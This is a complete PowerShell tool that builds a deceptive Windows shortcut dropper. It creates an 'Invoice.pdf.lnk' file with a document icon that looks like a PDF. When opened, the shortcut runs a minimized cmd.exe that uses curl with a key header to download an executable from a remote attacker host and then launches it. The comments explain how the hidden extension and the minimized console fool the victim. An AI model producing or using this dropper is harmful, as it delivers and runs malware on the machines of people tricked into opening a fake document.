# make_lnk.ps1 - single-file .lnk dropper.
#
# .lnk is the one extension Explorer never shows, even with "file name
# extensions" on: "Invoice.pdf.lnk" displays as "Invoice.pdf". The shortcut
# targets cmd.exe and pulls the payload with curl through the X-RBH-Key gate,
# then starts it. No PE is delivered - the .lnk is the whole file.
#
#   powershell -File tools\make_lnk.ps1 -Name "Invoice.pdf" \
#       -PayloadUrl "http://203.0.113.7:10013/s" -Key "prase-key"
param(
    [string]$Name = "Invoice.pdf",
    [string]$PayloadUrl = "http://127.0.0.1:10013/s",
    [string]$Key = "prase-key",
    [string]$OutDir = (Join-Path $env:USERPROFILE "Desktop"),
    [string]$PayloadName = "~rbh_stage1.exe",
    [string]$Icon = "%SystemRoot%\System32\imageres.dll,4",
    [string]$WorkDir = "$env:SystemRoot\System32"
)

$ErrorActionPreference = 'Stop'
$target = Join-Path $env:TEMP $PayloadName
# cmd needs the escaped quotes around the temp path; && keeps the start
# conditional on a successful pull.
$args = '/c curl -s -H "X-RBH-Key: ' + $Key + '" -o "' + $target + '" ' + $PayloadUrl +
        ' && start "" /b "' + $target + '"'

$lnkPath = Join-Path $OutDir ($Name + '.lnk')
$shell = New-Object -ComObject WScript.Shell
$shortcut = $shell.CreateShortcut($lnkPath)
$shortcut.TargetPath = "$env:SystemRoot\System32\cmd.exe"
$shortcut.Arguments = $args
$shortcut.WorkingDirectory = $WorkDir
$shortcut.WindowStyle = 7   # minimized: the console flashes rather than sits
$shortcut.IconLocation = $Icon
$shortcut.Description = $Name
$shortcut.Save()

Write-Output ("[+] " + $lnkPath)
Write-Output ("    displays as: " + $Name)
Write-Output ("    runs: " + $args)
